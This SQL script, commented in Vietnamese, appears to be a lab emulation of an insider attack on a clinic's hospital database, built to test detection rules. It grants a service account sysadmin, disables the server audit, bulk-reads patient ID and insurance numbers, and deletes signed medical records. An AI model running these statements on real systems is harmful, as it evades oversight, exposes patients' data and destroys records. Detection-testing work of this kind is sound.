-- variant_disable_audit_first.sql - bien the Kich ban 3: tat audit truoc roi moi doc/xoa benh an. Lab co lap.
-- MITRE: T1685 (ATT&CK v19; ban cu la T1562.001), T1005/T1485.
-- Chi chay o dot bien the cua seed_2. Cach chay va dieu kien: guide §8.6b.
-- Lenh tat audit tu sinh 33205 (action_id AL, class_type A) nen SC3-V4 van bao; cac buoc doc/xoa sau do khong con 33205.

-- --- P2: len sysadmin ---
SELECT SYSUTCDATETIME() AS VARIANT_P2_BatDau;
GO
ALTER SERVER ROLE [sysadmin] ADD MEMBER [CLINIC\SVC_HIS_Database];
GO
-- Cho 1 giay de moc KetThuc khong trung moc BatDau (lenh chay nhanh hon mot nhip dong ho).
WAITFOR DELAY '00:00:01';
GO
SELECT SYSUTCDATETIME() AS VARIANT_P2_KetThuc;
GO

-- Tach moc them role (SC3-VAR-P2) va moc tat audit (SC3-VAR-AUDITOFF) 20 giay: lon hon 2 lan pad 5 giay cua buoc gan nhan
-- cong do tre ghi audit 1 giay (QUEUE_DELAY).
WAITFOR DELAY '00:00:20';
GO

-- --- B1: tat audit (sinh 33205, action_id = AL) ---
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_BatDau;
GO
USE master;
GO
ALTER SERVER AUDIT [Audit_BaoVeDuLieuBenhAn_TT13] WITH (STATE = OFF);
GO
-- Cho 1 giay, cung ly do nhu P2.
WAITFOR DELAY '00:00:01';
GO
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_KetThuc;
GO

-- B2: doc hang loat + xoa benh an da ky. Audit da tat nen khong sinh 33205.
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE DaKySoTT13 = 1;
GO
